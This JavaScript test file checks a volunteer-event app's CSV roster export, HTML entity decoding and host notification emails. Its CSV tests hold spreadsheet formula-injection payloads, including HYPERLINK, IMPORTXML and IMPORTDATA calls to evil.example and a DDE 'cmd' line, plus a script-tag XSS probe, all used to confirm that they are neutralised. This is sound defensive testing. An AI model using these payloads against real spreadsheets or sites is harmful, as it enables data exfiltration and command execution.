import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import test from 'node:test';
import { escapeHtml, renderMarkdown } from '../markdown.js';
import * as volunteerFormUtilsModule from '../components/volunteer/form-utils.js';
import * as volunteerManageUtilsModule from '../volunteer/manage-utils.js';
import * as volunteerResponsesModule from '../volunteer/responses.js';
import {
	buildVolunteerQuestionCsvColumns,
	buildVolunteerRosterCsv,
	plainTextFromHtml,
	resolveVolunteerResponseEntries
} from '../volunteer/responses.js';
import { parseCsvRows } from './groupAccountingRules.js';
import * as volunteerHostNotificationsModule from './volunteerHostNotifications.js';
import { createVolunteerHostNotificationsHandler } from './volunteerHostNotifications.js';
import * as hostNotificationsRoute from '../../routes/api/v1/volunteer-host-notifications/+server.js';

let clientIpOctet = 10;
function nextIp() {
	clientIpOctet += 1;
	return `198.51.100.${clientIpOctet}`;
}

test('volunteer helper modules expose only active production exports', () => {
	assert.deepEqual(Object.keys(volunteerResponsesModule).sort(), [
		'buildVolunteerQuestionCsvColumns',
		'buildVolunteerRosterCsv',
		'plainTextFromHtml',
		'resolveVolunteerResponseEntries'
	]);
	for (const privateExport of [
		'decodeHtmlEntities',
		'sortCustomQuestions',
		'extractRawResponseValue',
		'formatVolunteerResponseValue',
		'sanitizeCsvCellValue',
		'formatCsvCell',
		'formatCsvValue',
		'buildVolunteerQuestionCsvCells'
	]) {
		assert.equal(Object.hasOwn(volunteerResponsesModule, privateExport), false);
	}

	for (const nonReExportedCsvHelper of [
		'buildVolunteerRosterCsv',
		'formatCsvCell',
		'formatCsvValue',
		'sanitizeCsvCellValue'
	]) {
		assert.equal(Object.hasOwn(volunteerManageUtilsModule, nonReExportedCsvHelper), false);
	}

	assert.deepEqual(Object.keys(volunteerFormUtilsModule).sort(), [
		'buildEmailPayload',
		'buildEventUpdatePayload',
		'buildOpportunityPayload',
		'buildQuestionPayload',
		'buildShiftPayload',
		'ensureArray',
		'ensureConfirmationBlock',
		'ensureDefaultEmail',
		'mapEmailRecordToFormDetails',
		'mapEventRecordToFormDetails',
		'mapOpportunityRecordToFormDetails',
		'mapQuestionRecordToFormDetails',
		'mapShiftRecordToFormDetails',
		'normalizeConfirmationEmailBody',
		'numberOrNull',
		'removeConfirmationBlock',
		'toLocalDatetime'
	]);
	for (const privateExport of ['CONFIRMATION_TOKEN', 'toIso']) {
		assert.equal(Object.hasOwn(volunteerFormUtilsModule, privateExport), false);
	}

	assert.deepEqual(Object.keys(volunteerHostNotificationsModule).sort(), [
		'createVolunteerHostNotificationsHandler'
	]);
	for (const privateExport of [
		'loadEventHostRecipients',
		'loadEventSignupResponseEntries',
		'buildEmailContent'
	]) {
		assert.equal(Object.hasOwn(volunteerHostNotificationsModule, privateExport), false);
	}
});

test('plainTextFromHtml decodes apostrophes, quotes, and symbols in a single pass without weakening escapeHtml', () => {
	assert.equal(
		escapeHtml(`Rider's "check" <script>&`),
		'Rider&#39;s &quot;check&quot; &lt;script&gt;&amp;'
	);

	assert.equal(plainTextFromHtml(null), '');
	assert.equal(plainTextFromHtml(undefined), '');
	assert.equal(
		plainTextFromHtml(
			'<p>Rider&#39;s &amp; organizer&#x27;s &#8217; &quot;gear&quot;&nbsp;&mdash; ok</p>'
		),
		'Rider\'s & organizer\'s ’ "gear" — ok'
	);

	// Single-pass decoding must not double-decode escaped entity literals
	assert.equal(
		plainTextFromHtml('<span>&amp;#39; &amp;quot; &amp;lt;script&amp;gt;</span>'),
		'&#39; &quot; &lt;script&gt;'
	);

	// Markdown rendered HTML -> plainTextFromHtml strips tags first, then decodes entities
	const rendered = renderMarkdown(
		`Welcome to **Tour de Tempe**! Bring your rider's ID, "water bottle", & check in < 15 min early.`
	);
	assert.match(rendered, /&#39;/);
	assert.match(rendered, /&quot;/);

	const preview = plainTextFromHtml(rendered);
	assert.equal(
		preview,
		`Welcome to Tour de Tempe! Bring your rider's ID, "water bottle", & check in < 15 min early.`
	);
	assert.doesNotMatch(preview, /&#39;|&quot;|&amp;|&lt;/);

	// Truncating plain text never slices mid-entity (at 220 chars, raw HTML would slice inside &#39;)
	const longRendered = renderMarkdown(`${'A'.repeat(212)} rider's hydration station`);
	const plain = plainTextFromHtml(longRendered);
	const truncated = plain.length > 220 ? `${plain.slice(0, 220).trim()}…` : plain;
	assert.doesNotMatch(truncated, /&#\d*$/);
	assert.match(truncated, /rider's/);
});

test('resolveVolunteerResponseEntries and buildVolunteerQuestionCsvColumns sort questions and format all custom question field types cleanly', () => {
	const questions = [
		{
			id: 'q-shirt',
			label: 'T-Shirt Size',
			field_type: 'select',
			position: 2,
			opportunity_id: null
		},
		{
			id: 'q-certs',
			label: 'Certifications',
			field_type: 'multiselect',
			position: 1,
			opportunity_id: 'opp-med'
		},
		{
			id: 'q-waiver',
			label: 'Agree to safety briefing',
			field_type: 'checkbox',
			position: 3,
			opportunity_id: null
		},
		{
			id: 'q-bikes',
			label: 'Racks brought',
			field_type: 'number',
			position: 4,
			opportunity_id: 'opp-valet'
		}
	];

	const { questions: ordered } = buildVolunteerQuestionCsvColumns(questions);
	assert.deepEqual(
		ordered.map((q) => q.id),
		['q-certs', 'q-shirt', 'q-waiver', 'q-bikes']
	);

	assert.deepEqual(
		resolveVolunteerResponseEntries(
			[
				{ id: 'f1', question_id: 'q-certs', response: '["CPR","First Aid"]' },
				{ id: 'f2', question_id: 'q-waiver', response: false },
				{ id: 'f3', question_id: 'q-bikes', response: 0 },
				{ id: 'f4', question_id: 'q-shirt', response: '   ' }
			],
			questions
		).map((entry) => ({ questionId: entry.questionId, value: entry.value })),
		[
			{ questionId: 'q-certs', value: 'CPR, First Aid' },
			{ questionId: 'q-waiver', value: 'No' },
			{ questionId: 'q-bikes', value: '0' }
		]
	);

	// Deduplicates identical event-wide answers across multiple role signups and prefixes role titles when requested
	const responses = [
		{ id: 'r1', signup_id: 's1', question_id: 'q-shirt', response: 'Large' },
		{ id: 'r2', signup_id: 's2', question_id: 'q-shirt', response: 'Large' },
		{ id: 'r3', signup_id: 's1', question_id: 'q-certs', response: ['CPR', 'First Aid'] },
		{ id: 'r4', signup_id: 's2', question_id: 'q-waiver', response: true },
		{ id: 'r5', signup_id: 's2', question_id: 'q-bikes', response: '' },
		{ id: 'r6', signup_id: 's2', question_id: 'q-deleted', response: 'Legacy note' }
	];

	const entries = resolveVolunteerResponseEntries(responses, questions, {
		opportunityTitlesById: {
			'opp-med': 'First Aid Tent',
			'opp-valet': 'Bike Valet'
		},
		prefixOpportunityTitle: true
	});

	assert.deepEqual(
		entries.map((entry) => ({ label: entry.label, value: entry.value })),
		[
			{ label: 'First Aid Tent — Certifications', value: 'CPR, First Aid' },
			{ label: 'T-Shirt Size', value: 'Large' },
			{ label: 'Agree to safety briefing', value: 'Yes' },
			{ label: 'Response', value: 'Legacy note' }
		]
	);
});

test('buildVolunteerQuestionCsvColumns and buildVolunteerRosterCsv quote cells and neutralize formula-leading names, headers, and answers across whitespace, control, and format characters', () => {
	/**
	 * Extracts the raw quoted first cell (`Volunteer Name`) emitted by `buildVolunteerRosterCsv`.
	 *
	 * @param {unknown} value
	 */
	const rosterFirstCsvCell = (value) => {
		const singleRowCsv = buildVolunteerRosterCsv([{ volunteers: [{ name: value }] }]);
		const dataRow = singleRowCsv.slice(singleRowCsv.indexOf('\n') + 1, -1);
		const trailingEmptyCols = ',"","","","","","",""';
		assert.equal(dataRow.endsWith(trailingEmptyCols), true);
		return dataRow.slice(0, -trailingEmptyCols.length);
	};

	// Empty / nullish values remain empty quoted cells
	assert.equal(rosterFirstCsvCell(null), '""');
	assert.equal(rosterFirstCsvCell(undefined), '""');
	assert.equal(rosterFirstCsvCell(''), '""');

	// Safe values keep exact text while escaping quotes, commas, newlines, and hash symbols
	assert.equal(rosterFirstCsvCell('Alex "AJ" Rivera'), '"Alex ""AJ"" Rivera"');
	assert.equal(rosterFirstCsvCell('alex+volunteer@example.org'), '"alex+volunteer@example.org"');
	assert.equal(rosterFirstCsvCell('602-555-0101'), '"602-555-0101"');
	assert.equal(rosterFirstCsvCell('Channel #3\nTent B'), '"Channel #3\nTent B"');

	// Direct formula-leading characters (=, +, -, @) get a literal single-quote prefix
	assert.equal(rosterFirstCsvCell('=1+1'), '"\'=1+1"');
	assert.equal(
		rosterFirstCsvCell('=HYPERLINK("https://evil.example","Click")'),
		'"\'=HYPERLINK(""https://evil.example"",""Click"")"'
	);
	assert.equal(rosterFirstCsvCell("+cmd|' /C calc'!A0"), "\"'+cmd|' /C calc'!A0\"");
	assert.equal(rosterFirstCsvCell('+1-602-555-0199'), '"\'+1-602-555-0199"');
	assert.equal(rosterFirstCsvCell("-2+3+cmd|' /C calc'!A0"), "\"'-2+3+cmd|' /C calc'!A0\"");
	assert.equal(rosterFirstCsvCell('@SUM(A1:A2)'), '"\'@SUM(A1:A2)"');

	// Leading whitespace, ASCII C0/C1 controls, and Unicode format characters cannot bypass neutralization
	assert.equal(rosterFirstCsvCell('   =1+1'), '"\'   =1+1"');
	assert.equal(rosterFirstCsvCell('\t+SUM(A1:A2)'), '"\'\t+SUM(A1:A2)"');
	assert.equal(rosterFirstCsvCell('\r\n-1+1'), '"\'\r\n-1+1"');
	assert.equal(rosterFirstCsvCell('\u00a0@SUM(A1:A2)'), '"\'\u00a0@SUM(A1:A2)"');
	assert.equal(
		rosterFirstCsvCell('\u0000=IMPORTXML("https://evil.example","//a")'),
		'"\'\u0000=IMPORTXML(""https://evil.example"",""//a"")"'
	);
	assert.equal(rosterFirstCsvCell('\u001f+1+1'), '"\'\u001f+1+1"');
	assert.equal(rosterFirstCsvCell('\u007f-1+1'), '"\'\u007f-1+1"');
	assert.equal(rosterFirstCsvCell('\u0085@SUM(A1:A2)'), '"\'\u0085@SUM(A1:A2)"');
	assert.equal(rosterFirstCsvCell('\u200b=1+1'), '"\'\u200b=1+1"');
	assert.equal(rosterFirstCsvCell('\u200e+1+1'), '"\'\u200e+1+1"');
	assert.equal(rosterFirstCsvCell('\ufeff@SUM(A1:A2)'), '"\'\ufeff@SUM(A1:A2)"');

	// Custom question headers neutralize formula-leading labels (direct, whitespace, control, and format)
	const questions = [
		{ id: 'q1', label: 'Radio Channel #', field_type: 'text', position: 1 },
		{ id: 'q2', label: 'Dietary, Allergies & "Notes"', field_type: 'textarea', position: 2 },
		{
			id: 'q3',
			label: '=HYPERLINK("https://evil.example","Survey")',
			field_type: 'text',
			position: 3
		},
		{ id: 'q4', label: '  \t+SUM(A1:A2)', field_type: 'text', position: 4 },
		{ id: 'q5', label: '\u0000-cmd', field_type: 'multiselect', position: 5 },
		{
			id: 'q6',
			label: '\u200b@IMPORTDATA("https://evil.example")',
			field_type: 'number',
			position: 6
		}
	];

	const { headers } = buildVolunteerQuestionCsvColumns(questions);
	assert.deepEqual(headers, [
		'"Radio Channel #"',
		'"Dietary, Allergies & ""Notes"""',
		'"\'=HYPERLINK(""https://evil.example"",""Survey"")"',
		'"\'+SUM(A1:A2)"',
		'"\'\u0000-cmd"',
		'"\'\u200b@IMPORTDATA(""https://evil.example"")"'
	]);

	// Custom question answers neutralize formula-leading responses across all field types via buildVolunteerRosterCsv
	const answerProbeCsv = buildVolunteerRosterCsv(
		[
			{
				volunteers: [
					{
						name: 'Casey',
						responses: [
							{ question_id: 'q1', response: 'Channel #3' },
							{ question_id: 'q2', response: 'Peanut-free, "vegan"' },
							{ question_id: 'q3', response: '\ufeff   =1+1' },
							{ question_id: 'q4', response: "\u001f+cmd|' /C calc'!A0" },
							{ question_id: 'q5', response: ['\u200b@SUM(1,2)', 'CPR'] },
							{ question_id: 'q6', response: -5 }
						]
					}
				]
			}
		],
		questions
	);
	assert.deepEqual(parseCsvRows(answerProbeCsv)[1].slice(8), [
		'Channel #3',
		'Peanut-free, "vegan"',
		"'=1+1",
		"'\u001f+cmd|' /C calc'!A0",
		"'\u200b@SUM(1,2), CPR",
		"'-5"
	]);

	// End-to-end roster CSV export neutralizes names, contact fields, shift labels, headers, and answers
	const csv = buildVolunteerRosterCsv(
		[
			{
				shift: {
					opportunityTitle: '=Course "North" Marshal',
					optionLabel: '\u200b+Sat, 8:00 AM – 10:00 AM'
				},
				volunteers: [
					{
						name: "=CMD|' /C calc'!A0",
						email: '  @SUM(1,2)',
						phone: '+1-602-555-0199',
						emergencyContactName: '\t-2+3',
						emergencyContactPhone: '\u0000=1+1',
						status: '@approved',
						responses: [
							{ question_id: 'q1', response: 'Channel #4' },
							{ question_id: 'q2', response: '\r\n-Allergy "note"' },
							{ question_id: 'q3', response: '\u0000=IMPORTXML("https://evil.example","//a")' },
							{ question_id: 'q4', response: '\u200e+1+1' },
							{ question_id: 'q5', response: '["=Med","First Aid"]' },
							{ question_id: 'q6', response: '' }
						]
					},
					{
						name: '\u200b+Blair Chen',
						email: 'blair+ride@example.org',
						phone: '602-555-0102',
						emergencyContactName: 'Sam "Coach" Chen',
						emergencyContactPhone: '602-555-0103',
						status: 'checked_in',
						responses: [
							{ signup_id: 's1', question_id: 'q1', response: 'Channel #2' },
							{ signup_id: 's2', question_id: 'q1', response: '' }
						]
					}
				]
			}
		],
		questions
	);

	const parsed = parseCsvRows(csv);
	assert.equal(parsed.length, 3);
	assert.deepEqual(parsed[0], [
		'Volunteer Name',
		'Email',
		'Phone',
		'Emergency Contact Name',
		'Emergency Contact Phone',
		'Shift',
		'Shift Time',
		'Status',
		'Radio Channel #',
		'Dietary, Allergies & "Notes"',
		'\'=HYPERLINK("https://evil.example","Survey")',
		"'+SUM(A1:A2)",
		"'\u0000-cmd",
		'\'\u200b@IMPORTDATA("https://evil.example")'
	]);
	assert.deepEqual(parsed[1], [
		"'=CMD|' /C calc'!A0",
		"'  @SUM(1,2)",
		"'+1-602-555-0199",
		"'\t-2+3",
		"'\u0000=1+1",
		'\'=Course "North" Marshal',
		"'\u200b+Sat, 8:00 AM – 10:00 AM",
		"'@approved",
		'Channel #4',
		'\'-Allergy "note"',
		'\'\u0000=IMPORTXML("https://evil.example","//a")',
		"'\u200e+1+1",
		"'=Med, First Aid",
		''
	]);
	assert.deepEqual(parsed[2], [
		"'\u200b+Blair Chen",
		'blair+ride@example.org',
		'602-555-0102',
		'Sam "Coach" Chen',
		'602-555-0103',
		'\'=Course "North" Marshal',
		"'\u200b+Sat, 8:00 AM – 10:00 AM",
		'checked_in',
		'Channel #2',
		'',
		'',
		'',
		'',
		''
	]);
});

test('volunteer-host-notifications POST loads custom questions and responses for register emails and omits them for cancel emails', async () => {
	assert.equal(typeof hostNotificationsRoute.POST, 'function');

	const sentEmails = [];
	const fetchedResources = [];

	const handler = createVolunteerHostNotificationsHandler({
		async resolveVerifiedSession() {
			return {
				user: { id: 'vol-user-1', email: 'maya@example.org' }
			};
		},
		getConfiguredPublicOrigin() {
			return 'https://3fp.org';
		},
		async loadAssignmentContext(_fetch, assignmentId) {
			if (String(assignmentId) === 'assign-1') {
				return {
					assignment: { id: 'assign-1', status: 'approved', cancelled_at: null },
					signup: {
						id: 'signup-101',
						volunteer_user_id: 'vol-user-1',
						volunteer_name: 'Maya Lin',
						volunteer_email: 'maya@example.org',
						volunteer_phone: '480-555-0144'
					},
					shift: {
						id: 'shift-1',
						starts_at: '2026-11-15T15:00:00Z',
						ends_at: '2026-11-15T18:00:00Z',
						timezone: 'America/Phoenix'
					},
					opportunity: { id: 'opp-1', title: 'Course Marshal' },
					event: {
						id: 'event-9',
						slug: 'tempe-fall-ride',
						title: 'Tempe Fall Ride',
						host_user_id: 'host-1',
						register_notifications: true,
						cancel_notifications: true,
						contact_email: 'organizer@example.org'
					}
				};
			}
			if (String(assignmentId) === 'assign-2') {
				return {
					assignment: { id: 'assign-2', status: 'pending', cancelled_at: null },
					signup: {
						id: 'signup-102',
						volunteer_user_id: 'vol-user-1',
						volunteer_name: 'Maya Lin',
						volunteer_email: 'maya@example.org',
						volunteer_phone: '480-555-0144'
					},
					shift: {
						id: 'shift-2',
						starts_at: '2026-11-15T18:00:00Z',
						ends_at: '2026-11-15T20:00:00Z',
						timezone: 'America/Phoenix'
					},
					opportunity: { id: 'opp-2', title: 'First Aid Tent' },
					event: {
						id: 'event-9',
						slug: 'tempe-fall-ride',
						title: 'Tempe Fall Ride',
						host_user_id: 'host-1',
						register_notifications: true,
						cancel_notifications: true,
						contact_email: 'organizer@example.org'
					}
				};
			}
			if (String(assignmentId) === 'assign-cancel') {
				return {
					assignment: {
						id: 'assign-cancel',
						status: 'cancelled',
						cancelled_at: '2026-11-10T12:00:00Z'
					},
					signup: {
						id: 'signup-101',
						volunteer_user_id: 'vol-user-1',
						volunteer_name: 'Maya Lin',
						volunteer_email: 'maya@example.org',
						volunteer_phone: '480-555-0144'
					},
					shift: {
						id: 'shift-1',
						starts_at: '2026-11-15T15:00:00Z',
						ends_at: '2026-11-15T18:00:00Z',
						timezone: 'America/Phoenix'
					},
					opportunity: { id: 'opp-1', title: 'Course Marshal' },
					event: {
						id: 'event-9',
						slug: 'tempe-fall-ride',
						title: 'Tempe Fall Ride',
						host_user_id: 'host-1',
						register_notifications: true,
						cancel_notifications: true
					}
				};
			}
			return null;
		},
		async fetchSingle(_fetch, resource) {
			fetchedResources.push(`single:${resource}`);
			if (resource === 'profiles') {
				return { user_id: 'host-1', email: 'host@example.org', full_name: 'Event Host' };
			}
			return null;
		},
		async fetchList(_fetch, resource, options) {
			fetchedResources.push(`list:${resource}:${JSON.stringify(options?.params ?? {})}`);
			if (resource === 'v-volunteer-event-hosts-with-profiles') {
				return [];
			}
			if (resource === 'volunteer-custom-questions') {
				return [
					{
						id: 'q-shirt',
						label: 'T-Shirt Size',
						field_type: 'select',
						position: 1,
						opportunity_id: null
					},
					{
						id: 'q-cert',
						label: 'Medical Cert <Level>',
						field_type: 'multiselect',
						position: 2,
						opportunity_id: 'opp-2'
					}
				];
			}
			if (resource === 'volunteer-signup-responses') {
				return [
					{ id: 'resp-1', signup_id: 'signup-101', question_id: 'q-shirt', response: 'Medium' },
					{ id: 'resp-2', signup_id: 'signup-102', question_id: 'q-shirt', response: 'Medium' },
					{
						id: 'resp-3',
						signup_id: 'signup-102',
						question_id: 'q-cert',
						response: ['EMT', 'CPR <script>alert(1)</script>']
					}
				];
			}
			return [];
		},
		async sendEmail(payload) {
			sentEmails.push(payload);
		}
	});

	const registerRes = await handler({
		request: new Request('https://3fp.org/api/v1/volunteer-host-notifications', {
			method: 'POST',
			headers: { 'content-type': 'application/json' },
			body: JSON.stringify({
				type: 'register',
				assignment_ids: ['assign-1', 'assign-2']
			})
		}),
		cookies: { get: () => null },
		fetch: async () => new Response('{}'),
		getClientAddress: () => nextIp()
	});

	assert.equal(registerRes.status, 200);
	assert.deepEqual(await registerRes.json(), {
		success: true,
		recipients: 1,
		failedEvents: 0,
		errors: []
	});
	assert.equal(sentEmails.length, 1);

	const registerMail = sentEmails[0];
	assert.deepEqual(registerMail.to, ['host@example.org']);
	assert.equal(registerMail.subject, 'New volunteer signup: Tempe Fall Ride');
	assert.match(registerMail.text, /Signup responses:\n- T-Shirt Size: Medium/);
	assert.match(
		registerMail.text,
		/- First Aid Tent — Medical Cert <Level>: EMT, CPR <script>alert\(1\)<\/script>/
	);
	assert.match(registerMail.html, /<p><strong>Signup responses<\/strong><br \/>/);
	assert.match(registerMail.html, /<strong>T-Shirt Size:<\/strong> Medium/);
	assert.match(
		registerMail.html,
		/<strong>First Aid Tent — Medical Cert &lt;Level&gt;:<\/strong> EMT, CPR &lt;script&gt;alert\(1\)&lt;\/script&gt;/
	);
	assert.doesNotMatch(registerMail.html, /<script>/i);

	// Cancel notification must NOT query responses or render Signup responses
	fetchedResources.length = 0;
	const cancelRes = await handler({
		request: new Request('https://3fp.org/api/v1/volunteer-host-notifications', {
			method: 'POST',
			headers: { 'content-type': 'application/json' },
			body: JSON.stringify({
				type: 'cancel',
				assignment_id: 'assign-cancel'
			})
		}),
		cookies: { get: () => null },
		fetch: async () => new Response('{}'),
		getClientAddress: () => nextIp()
	});

	assert.equal(cancelRes.status, 200);
	assert.equal(sentEmails.length, 2);
	assert.equal(
		fetchedResources.some((entry) => entry.includes('volunteer-signup-responses')),
		false
	);
	assert.doesNotMatch(sentEmails[1].text, /Signup responses:/);
	assert.doesNotMatch(sentEmails[1].html, /Signup responses/);
});

test('createVolunteerHostNotificationsHandler omits Signup responses section when register signup has empty responses', async () => {
	/** @type {any[]} */
	const sentEmails = [];

	const handler = createVolunteerHostNotificationsHandler({
		async resolveVerifiedSession() {
			return {
				user: { id: 'vol-user-2', email: 'alex@example.org' }
			};
		},
		getConfiguredPublicOrigin() {
			return 'https://3fp.org';
		},
		async loadAssignmentContext(_fetch, assignmentId) {
			if (String(assignmentId) === 'assign-empty-1') {
				return {
					assignment: { id: 'assign-empty-1', status: 'approved', cancelled_at: null },
					signup: {
						id: 'signup-empty-1',
						volunteer_user_id: 'vol-user-2',
						volunteer_name: 'Alex Rivera',
						volunteer_email: 'alex@example.org'
					},
					shift: {
						id: 'shift-empty-1',
						starts_at: '2026-11-15T14:00:00Z',
						ends_at: '2026-11-15T16:00:00Z',
						timezone: 'UTC'
					},
					opportunity: { id: 'opp-1', title: 'Setup' },
					event: {
						id: 'event-1',
						slug: 'morning-cleanup',
						title: 'Morning Cleanup',
						host_user_id: 'host-2',
						register_notifications: true
					}
				};
			}
			return null;
		},
		async fetchSingle(_fetch, resource) {
			if (resource === 'profiles') {
				return { user_id: 'host-2', email: 'cleanup-host@example.org', full_name: 'Cleanup Host' };
			}
			return null;
		},
		async fetchList(_fetch, resource) {
			if (resource === 'volunteer-custom-questions') {
				return [
					{
						id: 'q-shirt',
						label: 'T-Shirt Size',
						field_type: 'select',
						position: 1,
						opportunity_id: null
					}
				];
			}
			return [];
		},
		async sendEmail(payload) {
			sentEmails.push(payload);
		}
	});

	const res = await handler({
		request: new Request('https://3fp.org/api/v1/volunteer-host-notifications', {
			method: 'POST',
			headers: { 'content-type': 'application/json' },
			body: JSON.stringify({
				type: 'register',
				assignment_id: 'assign-empty-1'
			})
		}),
		cookies: { get: () => null },
		fetch: async () => new Response('[]'),
		getClientAddress: () => nextIp()
	});

	assert.equal(res.status, 200);
	assert.deepEqual(await res.json(), {
		success: true,
		recipients: 1,
		failedEvents: 0,
		errors: []
	});
	assert.equal(sentEmails.length, 1);
	assert.equal(sentEmails[0].subject, 'New volunteer signup: Morning Cleanup');
	assert.match(sentEmails[0].text, /Name: Alex Rivera/);
	assert.doesNotMatch(sentEmails[0].text, /Signup responses:/);
	assert.doesNotMatch(sentEmails[0].html, /Signup responses/);
});

test('volunteer event signup page enforces pre-flight validation, shift removal sync, response persistence before host notifications, and finished-event banner gating', () => {
	const volunteerPageSource = readFileSync(
		resolve('src/routes/volunteer/[slug]/+page.svelte'),
		'utf8'
	);

	// 1. Multi-role active shift preloading without gating preset on opportunitiesRaw?.length > 1
	assert.equal(
		volunteerPageSource.includes('opportunitiesRaw?.length > 1'),
		false,
		'initialShiftIds should not clear saved shifts on multi-opportunity events'
	);
	assert.match(
		volunteerPageSource,
		/const preset = \[\.\.\.\(opportunity\.defaultShiftIds \?\? \[\]\)\]/
	);

	// 2. Removal opportunities & actionable opportunities support unchecking all saved shifts
	assert.match(volunteerPageSource, /const removalOpportunities = \$derived/);
	assert.match(volunteerPageSource, /const actionableOpportunities = \$derived/);
	assert.match(volunteerPageSource, /Update my shifts/);

	// 3. Pre-flight validation runs before the sequential submission loop and resets loading in finally
	const bulkFnStart = volunteerPageSource.indexOf('async function handleBulkSignupSubmission()');
	const singleFnStart = volunteerPageSource.indexOf('async function handleSignupSubmission(');
	assert.ok(bulkFnStart > 0 && singleFnStart > bulkFnStart);
	const bulkBody = volunteerPageSource.slice(bulkFnStart, singleFnStart);

	const preflightIdx = bulkBody.indexOf('validateOpportunitiesBeforeSubmit(actionable)');
	const smsValidateIdx = bulkBody.indexOf('validateInlineSmsInput(');
	const networkLoopIdx = bulkBody.indexOf('for (const opportunity of actionable)');
	assert.ok(
		preflightIdx > 0 && smsValidateIdx > preflightIdx && networkLoopIdx > smsValidateIdx,
		'pre-flight question and SMS validation must run before any role network request'
	);
	assert.match(bulkBody, /finally\s*\{\s*resetRoleLoadingStates\(actionable\);/s);

	// 4. handleSignupSubmission deletes removed shifts and awaits syncSignupResponses before returning
	const singleFnEnd = volunteerPageSource.indexOf('async function handleCancelSignup(');
	const singleBody = volunteerPageSource.slice(singleFnStart, singleFnEnd);
	assert.match(singleBody, /await deleteVolunteerSignupShift\(row\.id\)/);
	assert.match(
		singleBody,
		/await syncSignupResponses\(signupRecord,\s*opportunity,\s*latestForm\)/
	);

	// Host notification runs in handleBulkSignupSubmission AFTER all handleSignupSubmission calls finish
	const notifyIdx = bulkBody.indexOf('notifyVolunteerHosts({');
	assert.ok(notifyIdx > networkLoopIdx);

	// 5. Unauthenticated #ready-volunteer-heading prompt is gated on !eventFinished && !isSponsorshipPreview
	assert.match(
		volunteerPageSource,
		/<!-- Instruction banner -->\s*\{#if !eventFinished && !isSponsorshipPreview\}[\s\S]*?href="#ready-volunteer-heading"/
	);

	// 6. Imports shared plainTextFromHtml with HTML entity decoding
	assert.match(
		volunteerPageSource,
		/import\s*\{\s*plainTextFromHtml\s*\}\s*from\s*'#lib\/volunteer\/responses'/
	);
});

test('organizer manage view passes customQuestions and renders Lane Lines Signup Responses in rows, roster cards, print view, and CSV export', () => {
	const managePageSource = readFileSync(
		resolve('src/routes/volunteer/[slug]/manage/+page.svelte'),
		'utf8'
	);
	const signupManagementSource = readFileSync(
		resolve('src/lib/components/volunteer/manage/SignupManagement.svelte'),
		'utf8'
	);
	const approvedRosterSource = readFileSync(
		resolve('src/lib/components/volunteer/manage/ApprovedRoster.svelte'),
		'utf8'
	);

	assert.match(managePageSource, /<SignupManagement[\s\S]*?\{customQuestions\}/);

	// SignupManagement (unified Volunteers + Roster workspace) renders Signup Responses in detail rows, printable table, and CSV export
	assert.match(signupManagementSource, /resolveVolunteerResponseEntries/);
	assert.match(signupManagementSource, /buildVolunteerQuestionCsvColumns/);
	assert.match(
		signupManagementSource,
		/buildVolunteerRosterCsv\(allRosterGroups,\s*customQuestions\)/
	);
	assert.match(signupManagementSource, /Signup Responses/);
	assert.match(signupManagementSource, /rounded-none border-l-4/);
	assert.match(signupManagementSource, /<th>Responses<\/th>/);

	// ApprovedRoster renders Signup Responses on cards, printable table, and formula-safe encodeURIComponent CSV export
	assert.match(approvedRosterSource, /resolveVolunteerResponseEntries/);
	assert.match(approvedRosterSource, /buildVolunteerQuestionCsvColumns/);
	assert.match(
		approvedRosterSource,
		/buildVolunteerRosterCsv\(allShiftsWithVolunteers,\s*customQuestions\)/
	);
	assert.match(approvedRosterSource, /Signup Responses/);
	assert.match(approvedRosterSource, /encodeURIComponent\(csvBody\)/);
	assert.match(approvedRosterSource, /<th>Responses<\/th>/);
});
